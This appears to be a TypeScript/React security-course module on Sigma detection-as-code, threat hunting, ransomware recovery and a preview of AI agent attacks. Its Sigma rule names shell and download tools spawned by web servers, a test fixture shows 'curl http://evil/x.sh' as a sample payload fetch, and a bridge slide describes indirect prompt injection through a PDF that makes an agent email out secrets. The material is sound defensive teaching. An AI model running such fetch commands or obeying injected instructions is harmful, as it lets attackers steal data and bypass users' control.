import type { Topic } from '@/types/content';
import { Callout } from '@/components/Callout';
import {
  CheckQuestion,
  CodeWalkthrough,
  Fragment,
  StateTrace,
} from '@/primitives';
import { IrDetectionAndForensicsLab } from './labs/IrDetectionAndForensicsLab';

const SIGMA_DAC_RULE_CODE = `# rules/linux/lnx_memfd_or_web_lolbin.yml (Detection-as-Code Sigma Rule)
title: Web Worker Spawning Network Utility or Memfd Payload
id: 9b7c2f10-4e19-4a12-9f44-01a8e4c21099
status: stable
logsource:
  product: linux
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith: ['/nginx', '/node', '/gunicorn', '/java']
  selection_child:
    Image|endswith: ['/curl', '/wget', '/sh', '/bash']
  selection_memfd:
    CommandLine|contains: '/memfd:'
  filter_healthcheck:
    CommandLine|contains: 'http://127.0.0.1:8080/healthz'
  condition: (selection_parent and selection_child and not filter_healthcheck) or selection_memfd
level: high
# CI Gate: sigma convert -t splunk ... && python tests/replay_fixtures.py`;

function ThreatHuntingCoverageSvg() {
  return (
    <svg
      viewBox="0 0 840 326"
      style={{ width: '100%', height: 'auto', display: 'block', maxWidth: 840, margin: '0 auto' }}
      role="img"
      aria-label="Hypothesis-driven Threat Hunting and Telemetry Coverage Matrix correlating Kernel eBPF, CloudTrail/IAM, Kubernetes Audit, and DNS/NetFlow logs to catch adversary dwell time before ransomware or exfiltration"
    >
      <rect x="10" y="8" width="820" height="310" rx="10" fill="var(--bg-elevated)" stroke="var(--accent-border)" strokeWidth="1.5" />
      <text x="26" y="30" fontSize="11.4" fontWeight="700" fill="var(--accent)">
        Hypothesis-Driven Threat Hunting &amp; Telemetry Coverage Matrix (Minimizing Dwell Time)
      </text>

      <rect x="24" y="48" width="186" height="128" rx="8" fill="var(--accent-soft)" stroke="var(--accent)" strokeWidth="1.4" />
      <text x="117" y="70" textAnchor="middle" fontSize="10.2" fontWeight="700" fill="var(--accent)">
        1. Kernel eBPF (Falco)
      </text>
      <text x="117" y="90" textAnchor="middle" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--text)">
        execve · memfd · ptrace
      </text>
      <text x="117" y="108" textAnchor="middle" fontSize="8.5" fill="var(--text-secondary)">
        Catches: Fileless implants,
      </text>
      <text x="117" y="124" textAnchor="middle" fontSize="8.5" fill="var(--text-secondary)">
        LOLBins, container drift
      </text>
      <text x="117" y="156" textAnchor="middle" fontSize="8.3" fontFamily="var(--font-mono)" fill="var(--warn)">
        Blind: Cloud IAM API calls
      </text>

      <rect x="226" y="48" width="186" height="128" rx="8" fill="var(--ok-soft)" stroke="var(--ok)" strokeWidth="1.4" />
      <text x="319" y="70" textAnchor="middle" fontSize="10.2" fontWeight="700" fill="var(--ok)">
        2. CloudTrail / STS
      </text>
      <text x="319" y="90" textAnchor="middle" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--text)">
        AssumeRole · GetSecret
      </text>
      <text x="319" y="108" textAnchor="middle" fontSize="8.5" fill="var(--text-secondary)">
        Catches: Token replay from
      </text>
      <text x="319" y="124" textAnchor="middle" fontSize="8.5" fill="var(--text-secondary)">
        external ASNs, PassRole
      </text>
      <text x="319" y="156" textAnchor="middle" fontSize="8.3" fontFamily="var(--font-mono)" fill="var(--warn)">
        Blind: Host RAM tampering
      </text>

      <rect x="428" y="48" width="186" height="128" rx="8" fill="var(--purple-soft)" stroke="var(--purple)" strokeWidth="1.4" />
      <text x="521" y="70" textAnchor="middle" fontSize="10.2" fontWeight="700" fill="var(--purple)">
        3. K8s API Audit Log
      </text>
      <text x="521" y="90" textAnchor="middle" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--text)">
        pods/exec · ClusterRole
      </text>
      <text x="521" y="108" textAnchor="middle" fontSize="8.5" fill="var(--text-secondary)">
        Catches: Interactive pod exec,
      </text>
      <text x="521" y="124" textAnchor="middle" fontSize="8.5" fill="var(--text-secondary)">
        privileged daemonset deploy
      </text>
      <text x="521" y="156" textAnchor="middle" fontSize="8.3" fontFamily="var(--font-mono)" fill="var(--warn)">
        Blind: App SQLi / BOLA
      </text>

      <rect x="630" y="48" width="186" height="128" rx="8" fill="var(--warn-soft)" stroke="var(--warn)" strokeWidth="1.4" />
      <text x="723" y="70" textAnchor="middle" fontSize="10.2" fontWeight="700" fill="var(--warn)">
        4. DNS / VPC Flow Logs
      </text>
      <text x="723" y="90" textAnchor="middle" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--text)">
        NXDOMAIN · C2 Beacons
      </text>
      <text x="723" y="108" textAnchor="middle" fontSize="8.5" fill="var(--text-secondary)">
        Catches: DNS tunneling,
      </text>
      <text x="723" y="124" textAnchor="middle" fontSize="8.5" fill="var(--text-secondary)">
        unexpected egress bursts
      </text>
      <text x="723" y="156" textAnchor="middle" fontSize="8.3" fontFamily="var(--font-mono)" fill="var(--warn)">
        Blind: TLS payload body
      </text>

      <rect x="24" y="194" width="792" height="110" rx="8" fill="var(--bg-subtle)" stroke="var(--border-strong)" />
      <text x="40" y="216" fontSize="10.6" fontWeight="700" fill="var(--text)">
        Structured Hunt Loop (Beyond Automated Alerts):
      </text>
      <text x="40" y="237" fontSize="9.3" fontFamily="var(--font-mono)" fill="var(--accent)">
        Hypothesis (ATT&amp;CK T1078/T1059) -&gt; Query Data Lake (Cross-Correlate eBPF + CloudTrail) -&gt;
      </text>
      <text x="40" y="256" fontSize="9.3" fontFamily="var(--font-mono)" fill="var(--ok)">
        Confirm Dwell Time / Lateral Scope -&gt; Codify Findings into Tested Sigma Rule in Git CI!
      </text>
      <text x="40" y="282" fontSize="9.1" fill="var(--text-secondary)">
        Rule of thumb: Every successful hunt must graduate into a low-SNR Detection-as-Code test so the team never hunts the same blind spot twice.
      </text>
    </svg>
  );
}

export const threatHuntingRansomwareAndBridgeTopic: Topic = {
  id: 'threat-hunting-ransomware-and-bridge',
  number: '11.3',
  title: 'Detection-as-Code, Threat Hunting, Ransomware Recovery & Lab',
  summary:
    'Operationalize Sigma Detection-as-Code CI pipelines, run hypothesis-driven threat hunts across telemetry layers, execute enterprise ransomware clean-room recovery, and bridge traditional IR telemetry to AI/Agentic Security (Ch 12).',
  status: 'ready',
  sections: [
    {
      id: 'detection-as-code-hunting-and-ransomware',
      number: '11.3.1',
      title: 'Detection-as-Code, Threat Hunting, Ransomware Recovery & Bridge to AI Security',
      depth: 'sota',
      summary:
        'Test Sigma rules in CI with telemetry replay, close telemetry blind spots via multi-plane hunting, rebuild cleanly from ransomware via WORM backups, and explore the Chapter 11 POE lab.',
      prerequisites: ['11.1.1', '11.2.1'],
      terms: [
        'Detection-as-Code (DaC)',
        'Hypothesis-Driven Threat Hunting',
        'Living-off-the-Land Binaries (LOLBins)',
        'S3 Object Lock (WORM) Backups',
        'Clean-Room Recovery',
      ],
      slides: [
        {
          id: 'detection-as-code-sigma-ci',
          title: 'Detection-as-Code (DaC): Versioned Sigma Rules & Replay Testing in CI',
          subtitle: 'Treating SIEM/Falco detections with unit tests, benign telemetry regression checks, and Git review',
          tag: '11.3 · SOTA · Detection Engineering',
          fragments: 2,
          takeaway:
            'Detection-as-Code compiles versioned Sigma rules in CI and replays both attack fixtures and production benign baselines to prevent broken syntax and alert storms before deployment.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.75rem' }}>
              <Fragment index={0}>
                <CodeWalkthrough
                  title="Portable Sigma Detection-as-Code Rule With Ancestry & Benign Filtering"
                  filename="rules/linux/lnx_memfd_or_web_lolbin.yml"
                  language="bash"
                  code={SIGMA_DAC_RULE_CODE}
                  steps={[
                    {
                      title: 'Bind Behavioral Process Ancestry',
                      lines: [9, 10, 11, 12],
                      tag: 'ANCESTRY',
                      explanation:
                        'Detects web/application runtimes (nginx, node, gunicorn, java) spawning unexpected interactive shells or network download utilities (LOLBins).',
                    },
                    {
                      title: 'Catch Fileless memfd Execution & Prune Known Healthchecks',
                      lines: [13, 14, 15, 16, 17],
                      tag: 'SNR TUNING',
                      explanation:
                        'Explicitly filters documented local healthcheck invocations while flagging any /memfd: execution path, keeping false positives near zero.',
                    },
                    {
                      title: 'Compile & Replay Telemetry Fixtures in CI',
                      lines: [18, 19],
                      tag: 'CI REPLAY',
                      explanation:
                        'CI translates the Sigma YAML to target SIEM syntax (Splunk/Elastic/OpenSearch) and runs automated replay fixtures asserting true-positive detection and 0 benign regressions.',
                    },
                  ]}
                />
              </Fragment>

              <Fragment index={1}>
                <div
                  style={{
                    padding: '0.55rem 0.72rem',
                    borderRadius: 8,
                    border: '1px solid var(--border-strong)',
                    background: 'var(--bg-elevated)',
                    fontSize: '0.76rem',
                    lineHeight: 1.45,
                  }}
                >
                  <strong style={{ color: 'var(--text)' }}>Concrete CI Replay Trace (3 Test Fixtures Run on Every Pull Request):</strong>
                  <div style={{ marginTop: 4, fontFamily: 'var(--font-mono)', fontSize: '0.72rem', display: 'flex', flexDirection: 'column', gap: 2 }}>
                    <div><span style={{ color: 'var(--ok)', fontWeight: 700 }}>PASS · ALERT    </span> parent=<code>/usr/sbin/nginx</code> child=<code>/usr/bin/curl</code> cmd=<code>curl http://evil/x.sh</code> (True Positive)</div>
                    <div><span style={{ color: 'var(--accent)', fontWeight: 700 }}>PASS · SILENT   </span> parent=<code>/usr/sbin/nginx</code> child=<code>/usr/bin/curl</code> cmd=<code>curl http://127.0.0.1:8080/healthz</code> (Benign Healthcheck)</div>
                    <div><span style={{ color: 'var(--ok)', fontWeight: 700 }}>PASS · ALERT    </span> parent=<code>/usr/bin/python3</code> child=<code>/memfd:kworker</code> cmd=<code>/memfd:kworker</code> (Fileless Memfd)</div>
                  </div>
                </div>
              </Fragment>

              <Fragment index={2}>
                <Callout kind="production" title="Detection Engineering Metrics That Matter (Plain-English Guide)">
                  <strong>Detection-as-Code (DaC)</strong> applies software-engineering habits (Git reviews, CI unit tests) to security alerts. <code>sigma convert</code> translates the YAML rule into vendor-specific queries (Splunk SPL, Elastic KQL, OpenSearch). Track three health numbers per rule: <strong>True-Positive Precision</strong> (real attacks ÷ total alerts), <strong>Mean Time to Detect (MTTD)</strong> (minutes from attack to alert, verified with safe purple-team drills), and <strong>Schema Breakage</strong> (catching log-field renames in CI before rules silently go blind).
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <>
              <p>
                Walk through the Sigma YAML rule line by line using the <code>CodeWalkthrough</code> controls. Lines 9–12 define two conditions: the parent process must be a web or app runtime (<code>nginx</code>, <code>node</code>, <code>gunicorn</code>, <code>java</code>) and the child must be a shell or download tool — known as a <strong>LOLBin</strong> (Living-off-the-Land Binary, meaning a legitimate tool already installed on the machine that attackers abuse). Lines 13–14 add an independent trigger for any command referencing <code>/memfd:</code> (fileless RAM execution). Lines 15–16 carve out the harmless localhost healthcheck, and line 17 combines them with clear boolean logic.
              </p>
              <p>
                The CI replay trace right below shows why storing rules in Git beats clicking around inside a SIEM web UI. Every Pull Request runs <code>sigma convert</code> to check syntax and replays saved JSON log events: the malicious <code>curl</code> triggers an alert, the local healthcheck stays silent, and the fileless <code>memfd</code> event triggers an alert. Without automated tests like this, a routine Kubernetes log-schema update can rename <code>ParentImage</code> and quietly blind dozens of rules for months!
              </p>
            </>
          ),
        },
        {
          id: 'threat-hunting-coverage-matrix',
          title: 'Hypothesis-Driven Threat Hunting & Telemetry Coverage Matrices',
          subtitle: 'Correlating kernel eBPF, CloudTrail IAM, Kubernetes Audit, and DNS/NetFlow to shrink attacker dwell time',
          tag: '11.3 · Mechanism · Threat Hunting',
          fragments: 2,
          takeaway:
            'Every single sensor has blind spots; hypothesis-driven threat hunting correlates host eBPF, cloud IAM, K8s audit, and egress telemetry to uncover silent dwell time and graduate hunts into Sigma rules.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.75rem' }}>
              <Fragment index={0}>
                <ThreatHuntingCoverageSvg />
              </Fragment>

              <Fragment index={1}>
                <div
                  style={{
                    padding: '0.58rem 0.75rem',
                    borderRadius: 8,
                    border: '1px solid var(--accent-border)',
                    background: 'var(--bg-elevated)',
                    fontSize: '0.77rem',
                    lineHeight: 1.44,
                  }}
                >
                  <strong style={{ color: 'var(--accent)' }}>Concrete Worked Mini-Hunt (4 Steps):</strong>
                  <div style={{ marginTop: 4, display: 'grid', gridTemplateColumns: 'repeat(2, minmax(0, 1fr))', gap: '0.4rem' }}>
                    <div style={{ minWidth: 0, color: 'var(--text-secondary)' }}><strong>1. Hypothesis:</strong> An attacker stole a pod&apos;s temporary AWS role and is reusing it from outside the VPC (ATT&amp;CK T1078).</div>
                    <div style={{ minWidth: 0, color: 'var(--text-secondary)' }}><strong>2. Multi-Plane Query:</strong> Join 30 days of <code>CloudTrail AssumeRole</code> calls with <strong>ASN</strong> (network owner ID) outside our cloud VPC + <code>eBPF</code> reads of <code>/var/run/secrets</code>.</div>
                    <div style={{ minWidth: 0, color: 'var(--text-secondary)' }}><strong>3. Finding:</strong> Discovered 1 pod calling <code>GetSecretValue</code> from a residential ISP IP 9 days ago — zero prior alerts!</div>
                    <div style={{ minWidth: 0, color: 'var(--text-secondary)' }}><strong>4. Graduate:</strong> Trigger PICERL containment and commit a new CI-tested Sigma rule catching off-VPC pod role replay automatically.</div>
                  </div>
                </div>
              </Fragment>

              <Fragment index={2}>
                <Callout kind="invariant" title="LOLBins & Plain-English Sensor Blind Spots">
                  Modern attackers skip custom malware and reuse built-in <strong>LOLBins</strong> (<code>curl</code>, <code>ssh</code>, <code>aws</code> CLI) with stolen keys, so hunters look for odd <em>combinations</em> across planes. Quick terms: <strong>ASN</strong> (Autonomous System Number — identifies who owns an IP range, e.g. AWS vs. a home ISP); <strong>SQLi</strong> (SQL injection); <strong>BOLA</strong> (reading another user&apos;s record by changing an ID); <strong>NXDOMAIN</strong> (&ldquo;domain does not exist&rdquo; DNS spikes hinting at malware probing random beacon domains).
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <>
              <p>
                Notice the yellow <code>Blind:</code> line at the bottom of every single card in the coverage matrix. No single sensor sees everything: eBPF sees memory-only Linux execution but cannot see someone abusing a stolen cloud IAM key from a laptop across the world; CloudTrail catches that external API call but has zero visibility into host RAM tampering; Kubernetes Audit logs catch <code>kubectl exec</code> but miss application-layer SQL injection or authorization bugs; DNS/VPC Flow logs spot weird outbound beacons but cannot read inside encrypted TLS payloads.
              </p>
              <p>
                That is why <strong>hypothesis-driven threat hunting</strong> starts from an <em>Assume Breach</em> mindset — a core principle of Zero Trust security meaning you behave as if an attacker might already be inside your network and actively look for them, instead of trusting perimeter firewalls alone. Walk through the 4-step worked mini-hunt card: start with a testable guess (Step 1), query 30–90 days across <em>two</em> complementary log planes (Step 2), confirm the hidden 9-day dwell time (Step 3), and immediately turn that query into a CI-tested Sigma rule (Step 4) so you never have to run the same manual hunt twice.
              </p>
            </>
          ),
        },
        {
          id: 'ransomware-containment-clean-room-recovery',
          title: 'Ransomware Containment, Identity Purge & Clean-Room Recovery',
          subtitle: 'Why paying ransom or restoring onto infected hosts fails—and how WORM backups + identity rebuild succeed',
          tag: '11.3 · Production · Ransomware IR',
          fragments: 2,
          takeaway:
            'Safe ransomware recovery isolates lateral network paths, resets compromised identity planes (KRBTGT/IdP/STS), verifies immutable WORM backups predate dwell time, and rebuilds onto clean-room compute.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.75rem' }}>
              <Fragment index={0}>
                <StateTrace
                  title="Enterprise Ransomware Recovery Sequence (Stop Spread -> Purge Identity -> Clean-Room)"
                  columns={['Phase', 'Critical Action', 'Trap to Avoid']}
                  steps={[
                    {
                      label: '1. Network Containment',
                      summary: 'Sever SMB/445, RDP/SSH, VPN, and cross-VPC peering while leaving encrypted hosts isolated for forensic triage.',
                      status: 'normal',
                      state: {
                        'Action': 'Block lateral ports + isolate infected subnets',
                        'Trap Avoided': 'Do NOT wipe/reimage before determining initial entry vector',
                        'Telemetry': 'Identify ransomware variant & earliest patient-zero timestamp',
                      },
                    },
                    {
                      label: '2. Identity Plane Reset',
                      summary: 'Double-rotate Active Directory KRBTGT (twice, >10h apart), revoke all IdP/SSO sessions & IAM STS tokens.',
                      status: 'normal',
                      state: {
                        'Action': 'Invalidate Golden Tickets, SAML/OIDC refresh tokens & SSH CAs',
                        'Trap Avoided': 'Restoring servers while attacker holds Domain Admin / OAuth tokens',
                        'Telemetry': 'Verify zero anomalous AssumeRole / Kerberos TGT minting',
                      },
                    },
                    {
                      label: '3. Immutable WORM Verify',
                      summary: 'Select backups in cross-account S3 Object Lock (Compliance Mode) / air-gapped vault predating attacker dwell time.',
                      status: 'ok',
                      state: {
                        'Action': 'Mount snapshot in isolated clean-room & scan for sleepers',
                        'Trap Avoided': 'Do NOT store backup admin creds in the same IdP/AD domain!',
                        'Telemetry': 'Confirm backup hash & zero persistence scripts inside snapshot',
                      },
                    },
                    {
                      label: '4. Clean-Room Rebuild',
                      summary: 'Provision fresh infrastructure via Terraform + SLSA-verified gold images; restore data only onto clean compute.',
                      status: 'ok',
                      state: {
                        'Action': 'Deploy patched images + Falco eBPF before restoring data',
                        'Trap Avoided': 'Never restore full OS disk images onto production without audit',
                        'Telemetry': 'Staged cutover under heightened SIEM & egress monitoring',
                      },
                    },
                  ]}
                />
              </Fragment>

              <Fragment index={1}>
                <div
                  style={{
                    padding: '0.55rem 0.75rem',
                    borderRadius: 8,
                    border: '1px solid var(--border-strong)',
                    background: 'var(--bg-elevated)',
                    fontSize: '0.76rem',
                    lineHeight: 1.44,
                  }}
                >
                  <strong style={{ color: 'var(--accent)' }}>Why Active Directory KRBTGT Needs Two Resets (Worked Mini-Trace):</strong>
                  <div style={{ marginTop: 4, fontFamily: 'var(--font-mono)', fontSize: '0.72rem', display: 'flex', flexDirection: 'column', gap: 2 }}>
                    <div>Before reset:  <span style={{ color: 'var(--text-secondary)' }}>current = v1 | previous = v0  -&gt; Attacker&apos;s forged Golden Ticket (v1) is VALID</span></div>
                    <div>After reset 1: <span style={{ color: 'var(--warn)' }}>current = v2 | previous = v1  -&gt; Forged v1 ticket is STILL accepted!</span></div>
                    <div>After reset 2: <span style={{ color: 'var(--ok)' }}>current = v3 | previous = v2  -&gt; Forged v1 ticket is REJECTED everywhere!</span></div>
                  </div>
                </div>
              </Fragment>

              <Fragment index={2}>
                <Callout kind="pitfall" title="The Shared-Control-Plane Backup Wipe Trap (And Plain-English Terms)">
                  Ransomware crews attack backup consoles and snapshot-delete APIs <em>first</em> before encrypting files. Keep backups in a <strong>separate cloud account</strong> using <strong>S3 Object Lock (Compliance Mode)</strong> — a Write-Once-Read-Many (<strong>WORM</strong>) lock where not even the root user can delete snapshots before expiry. Key terms: <strong>AD</strong> (Active Directory), <strong>KRBTGT</strong> (the master Kerberos ticket-signing key), <strong>Golden Ticket</strong> (a forged admin login minted with stolen KRBTGT), <strong>IdP</strong> (Identity Provider like Okta/Entra issuing SAML/OIDC logins), and <strong>dwell time</strong> (days the attacker lived inside before detonating).
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <>
              <p>
                Step through the four phases of the ransomware recovery trace carefully. In <strong>Phase 1</strong>, stop sideways spread by blocking file-sharing and remote-admin ports (SMB 445, RDP, SSH, VPN) while keeping encrypted patient-zero machines untouched for forensics. In <strong>Phase 2</strong>, reset the identity plane <em>before</em> bringing any server back online — otherwise the attacker simply logs right back in and hits encrypt a second time.
              </p>
              <p>
                Look at the mini-trace for <strong>Active Directory&apos;s <code>KRBTGT</code> double rotation</strong>: Kerberos intentionally remembers both its current key and its <em>previous</em> key so normal employee logins do not drop mid-rotation. Rotating only once leaves <code>v1</code> sitting in the &ldquo;previous&rdquo; slot, meaning a forged Golden Ticket signed with stolen <code>v1</code> keeps working! Waiting for replication (&gt;10 hours) and rotating a second time pushes <code>v1</code> out completely, invalidating every forged ticket.
              </p>
              <p>
                In <strong>Phase 3</strong>, always choose an immutable WORM backup <em>older than the attacker&apos;s earliest dwell time</em> so you do not restore a sleeper backdoor. In <strong>Phase 4</strong>, build brand-new compute servers from clean golden images and restore <em>data only</em> — never drag a full compromised OS disk image straight back into production.
              </p>
            </>
          ),
        },
        {
          id: 'lab-ir-detection-and-forensics',
          title: 'Interactive Lab · eBPF Kill-Chain Forensics, Sigma DaC & Ransomware Recovery',
          subtitle: 'Predict the IR or recovery outcome at Step 0, then trace syscall capture, RFC 3227 preservation, and clean-room rebuilds',
          tag: '11.3 · Interactive POE Lab',
          takeaway:
            'Resilient incident response combines kernel eBPF visibility, versioned Sigma CI rules, RFC 3227 Order-of-Volatility preservation, and clean-room WORM recovery.',
          visual: <IrDetectionAndForensicsLab />,
          notes: (
            <>
              <p>
                This interactive lab uses the <strong>POE (Predict–Observe–Explain)</strong> learning loop: at Step 0 (Initial Signal), click one of the three outcome buttons at the top right <em>before</em> clicking <strong>Next</strong>, then step through to Step 4 to see whether your intuition matched the trace.
              </p>
              <p>
                In <strong>Mode A (eBPF &amp; PICERL Forensics)</strong>, run Preset 1 (<em>Hasty Terminate</em>) first to watch how legacy <code>auditd</code> drops burst syscalls and deleting the pod wipes out the fileless <code>memfd</code> binary while stolen IAM tokens remain active. Then switch to Preset 2 (<em>Falco eBPF + PICERL</em>) to see how isolating egress first and dumping <code>/proc/&lt;pid&gt;/exe</code> + RAM before revoking STS preserves attribution.
              </p>
              <p>
                In <strong>Mode B (Sigma DaC &amp; Ransomware)</strong>, step through Preset 3 to trace a Detection-as-Code Pull Request filtering out benign CI traffic while catching LOLBin abuse in 4 minutes, and finish with Preset 4 to verify the full clean-room ransomware rebuild sequence (sever lateral paths → double-reset KRBTGT &amp; revoke IdP → verify S3 Object-Lock WORM backups → restore onto gold images).
              </p>
            </>
          ),
        },
        {
          id: 'bridge-ir-to-ai-security-ch10',
          title: 'Bridge to Chapter 12: Why Host & Cloud Telemetry Alone Miss AI Agent Attacks',
          subtitle: 'From OS syscalls and IAM audit trails to semantic token-stream poisoning and capability quarantine',
          tag: '11.3 · Bridge -> Chapter 12',
          fragments: 2,
          takeaway:
            'Traditional SIEM and eBPF sensors flag unauthorized binaries and syscalls—but when an LLM agent misuses legitimate MCP tools via Indirect Prompt Injection, security requires Chapter 12 AI & Capability Quarantine.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.75rem' }}>
              <Fragment index={0}>
                <StateTrace
                  title="Telemetry Blind Spot When Enterprise Workloads Gain Autonomous LLM Agents"
                  columns={['Layer', 'Traditional Host / Cloud IR (Ch 11)', 'New AI / Agentic Attack Surface (Ch 12)']}
                  steps={[
                    {
                      label: '1. Model Weights',
                      summary: 'eBPF sees Python loading a .pt checkpoint—until pickle __reduce__ runs inside the normal worker PID.',
                      status: 'normal',
                      state: {
                        'Ch 11 Telemetry': 'Sees authorized python3 reading model.pt from HuggingFace',
                        'Ch 12 Risk': 'Malicious pickle opcodes execute RCE before inference; cure = safetensors',
                      },
                    },
                    {
                      label: '2. Context & RAG Plane',
                      summary: 'Untrusted PDFs, GitHub issues, and emails enter the LLM prompt with valid user intent.',
                      status: 'fault',
                      state: {
                        'Ch 11 Telemetry': 'Valid HTTPS 200 OK fetch; zero OS syscall anomaly!',
                        'Ch 12 Risk': 'Indirect Prompt Injection hijacks the single-LLM control plane',
                      },
                    },
                    {
                      label: '3. MCP Tool Sinks',
                      summary: 'Agent invokes legitimate OAuth tools (send_email, post_slack) with tainted arguments.',
                      status: 'fault',
                      state: {
                        'Ch 11 Telemetry': 'Looks like normal authorized OAuth API call from agent service',
                        'Ch 12 Risk': 'Requires CaMeL Dual-LLM quarantine, provenance taint & Garak red-teaming',
                      },
                    },
                  ]}
                />
              </Fragment>

              <Fragment index={1}>
                <div
                  style={{
                    display: 'grid',
                    gridTemplateColumns: 'repeat(2, minmax(0, 1fr))',
                    gap: '0.5rem',
                  }}
                >
                  <div style={{ minWidth: 0, padding: '0.45rem 0.65rem', borderRadius: 7, border: '1px solid var(--border)', background: 'var(--bg-elevated)', fontSize: '0.76rem', lineHeight: 1.4 }}>
                    <strong style={{ color: 'var(--accent)' }}>pickle vs. safetensors:</strong> Python&apos;s <code>pickle</code> format can execute arbitrary code while loading model weights; <code>safetensors</code> stores pure numeric tensors with zero code execution.
                  </div>
                  <div style={{ minWidth: 0, padding: '0.45rem 0.65rem', borderRadius: 7, border: '1px solid var(--border)', background: 'var(--bg-elevated)', fontSize: '0.76rem', lineHeight: 1.4 }}>
                    <strong style={{ color: 'var(--accent)' }}>RAG &amp; Indirect Prompt Injection:</strong> Retrieval-Augmented Generation fetches external documents into a prompt; hidden instructions inside a PDF or issue can hijack what the model does next.
                  </div>
                  <div style={{ minWidth: 0, padding: '0.45rem 0.65rem', borderRadius: 7, border: '1px solid var(--border)', background: 'var(--bg-elevated)', fontSize: '0.76rem', lineHeight: 1.4 }}>
                    <strong style={{ color: 'var(--accent)' }}>MCP &amp; Confused-Deputy:</strong> Model Context Protocol connects LLMs to real tools (email, Slack, SQL); an agent tricked by untrusted text misuses its own valid OAuth permissions.
                  </div>
                  <div style={{ minWidth: 0, padding: '0.45rem 0.65rem', borderRadius: 7, border: '1px solid var(--border)', background: 'var(--bg-elevated)', fontSize: '0.76rem', lineHeight: 1.4 }}>
                    <strong style={{ color: 'var(--accent)' }}>CaMeL, FGSM/PGD &amp; Garak:</strong> CaMeL separates trusted planning from untrusted data parsing; FGSM/PGD are mathematical input-perturbation attacks; Garak is an automated LLM red-team scanner.
                  </div>
                </div>
              </Fragment>

              <Fragment index={2}>
                <Callout kind="research" title="Next Stop: Chapter 12 · AI, LLM & Agentic Security">
                  Chapter 12 builds directly on top of Chapter 11: you keep eBPF/SIEM guarding the container and host OS, while adding semantic defenses — weight safety (<code>safetensors</code>), Dual-LLM capability quarantine (<strong>CaMeL</strong>), Instruction Hierarchy, Constitutional Classifiers, Firecracker tool sandboxes, and automated <code>Garak</code> red-teaming.
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <>
              <p>
                Pause for a moment to appreciate how cleanly Chapter 11 hands the baton to Chapter 12. Everything you just mastered — eBPF syscall probes, Sigma rules, CloudTrail hunts, and PICERL containment — excels at catching <em>unauthorized binaries, weird system calls, and stolen tokens</em>. Step through the three rows of the comparison table to see where that classic lens goes blurry once an app runs an autonomous Large Language Model (LLM) agent.
              </p>
              <p>
                In Row 1, loading a poisoned <code>.pt</code> model file happens inside an authorized Python process — unless it executes obvious shell commands, it blends into normal boot noise. In Rows 2 and 3, an agent fetches an external PDF via a totally normal HTTPS <code>200 OK</code> call, reads hidden prompt-injection instructions inside the text, and fires an <em>authorized</em> <code>send_email</code> tool call carrying your secrets. From the Linux kernel&apos;s perspective, zero syscalls looked illegal!
              </p>
              <p>
                Skim the four plain-English preview cards so none of the Chapter 12 vocabulary feels foreign when you turn the page. In production, the two chapters layer together: Chapter 11&apos;s eBPF and SIEM watch the sandbox floor and cloud plane, while Chapter 12&apos;s semantic and capability defenses stop hijacked tool calls before they leave the agent.
              </p>
            </>
          ),
        },
        {
          id: 'check-sec-9-3',
          title: 'Retrieval Check · Threat Hunting & Ransomware Clean-Room Recovery',
          subtitle: 'Identify the mandatory sequence that prevents immediate re-encryption during ransomware recovery',
          tag: 'Check · Section 11.3',
          takeaway:
            'Effective ransomware recovery separates backup admin domains with immutable Object-Lock WORM storage, resets identity planes (KRBTGT/IdP/STS), and rebuilds fresh compute before restoring data.',
          visual: (
            <CheckQuestion
              scenario="A company suffers a ransomware incident traced to a compromised Domain Admin + AWS SSO session. They hold S3 Object-Lock backups from 14 days ago, and SIEM hunts confirm the attacker first entered 10 days ago."
              prompt="Which recovery action guarantees the organization will not be immediately re-compromised during restoration?"
              options={[
                {
                  id: 'a',
                  label: 'Reset AD KRBTGT twice, revoke IdP/STS sessions, rebuild fresh hosts, and restore the 14-day WORM backup.',
                },
                {
                  id: 'b',
                  label: 'Mount the 14-day backup onto the existing encrypted servers without rotating AD or SSO tokens.',
                },
                {
                  id: 'c',
                  label: 'Pay the ransom for a decryptor key and leave the compromised Domain Admin accounts active.',
                },
                {
                  id: 'd',
                  label: 'Restore yesterday’s snapshot (1 day old) because it minimizes data loss even though dwell time is 10 days.',
                },
              ]}
              correctId="a"
              explanation="Because the attacker held access starting 10 days ago, yesterday's snapshot (Option D) likely contains persisted backdoors, and restoring without resetting KRBTGT/SSO tokens (Options B and C) lets the attacker re-enter immediately. Resetting the identity plane first, rebuilding clean compute from gold images, and restoring verified WORM backups older than the 10-day dwell time (14 days ago) guarantees a clean recovery."
            />
          ),
          notes: (
            <>
              <p>
                Break this question down with two timestamps from the scenario: the attacker entered <strong>10 days ago</strong>, and the immutable WORM backup is <strong>14 days old</strong>. Because 14 days is older than the 10-day dwell time, that backup predates the breach.
              </p>
              <p>
                That immediately eliminates <strong>Option D</strong> (yesterday&apos;s snapshot was taken 9 days <em>after</em> the attacker entered, so it likely contains sleeper persistence). <strong>Option B</strong> fails twice — it restores onto infected compute and leaves stolen AD/SSO credentials working. <strong>Option C</strong> leaves Domain Admin wide open for immediate re-encryption (and ransom decryptors frequently fail or leave malware behind). <strong>Option A</strong> checks every box: double-reset <code>KRBTGT</code> to kill forged Golden Tickets, revoke IdP/STS tokens, provision clean-room hosts, and restore only the verified 14-day-old WORM backup (after saving forensic snapshots from patient zero first).
              </p>
            </>
          ),
        },
      ],
    },
  ],
};
